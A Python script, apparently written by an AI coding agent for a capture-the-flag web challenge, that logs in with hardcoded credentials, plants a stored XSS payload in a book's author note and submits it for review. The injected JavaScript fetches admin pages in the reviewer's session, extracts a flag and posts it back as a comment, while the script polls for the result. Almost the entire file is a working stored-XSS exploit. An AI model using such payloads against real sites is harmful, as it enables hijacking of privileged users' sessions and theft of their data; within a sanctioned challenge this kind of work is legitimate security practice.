#!/usr/bin/env python3
import re
import time
from pathlib import Path
from urllib.parse import urljoin

import requests

BASE = "http://chal2.teagod.tech:3000/"
USER = "cx6cd5df0dc54a"
PW = "Pw!4a0bc3cf10cf272f"
BID = "14"
OUT = Path(__file__).with_suffix("").parent / "hardcoded_xss_pages"
OUT.mkdir(exist_ok=True)


def save(name, resp):
    (OUT / f"{name}.html").write_text(resp.text, encoding="utf-8", errors="replace")
    print(f"\n=== {name} {resp.status_code} {resp.url} ===")
    print(resp.text[:1800].replace("\n", "\\n"))
    flags = re.findall(r"NHNC\{[^}]+\}", resp.text)
    if flags:
        print("FLAGS " + " ".join(flags))


def main():
    s = requests.Session()
    save("login", s.post(urljoin(BASE, "/login"), data={"username": USER, "password": PW}, timeout=10))
    js = (
        "(()=>{let P=['/api/me','/admin','/admin/reviews','/review','/reviews','/books/14'];"
        "Promise.all(P.map(u=>fetch(u).then(r=>r.text()).catch(e=>''))).then(a=>{let t=a.join('\\n');"
        "let m=t.match(/NHNC\\{[^}]+\\}/);"
        "fetch('/api/books/14/comments',{method:'POST',headers:{'Content-Type':'application/json'},"
        "body:JSON.stringify({content:(m?m[0]:('HCXSS:'+t.slice(0,470)))})})})})()"
    )
    payload = f"<img src=x onerror=\"{js}\">"
    data = {
        "title": "Codex hardcoded xss",
        "summary": "hardcoded callback",
        "author_note": payload,
        "content": "body",
    }
    save("edit", s.post(urljoin(BASE, f"/books/{BID}/edit"), data=data, timeout=10, allow_redirects=True))
    save("submit_review", s.post(urljoin(BASE, f"/books/{BID}/submit-review"), timeout=10, allow_redirects=True))
    for i in range(35):
        r = s.get(urljoin(BASE, f"/books/{BID}"), timeout=10)
        save(f"detail_{i}", r)
        if "NHNC{" in r.text or "HCXSS:" in r.text:
            print("CALLBACK_SEEN")
            return
        time.sleep(3)


if __name__ == "__main__":
    main()
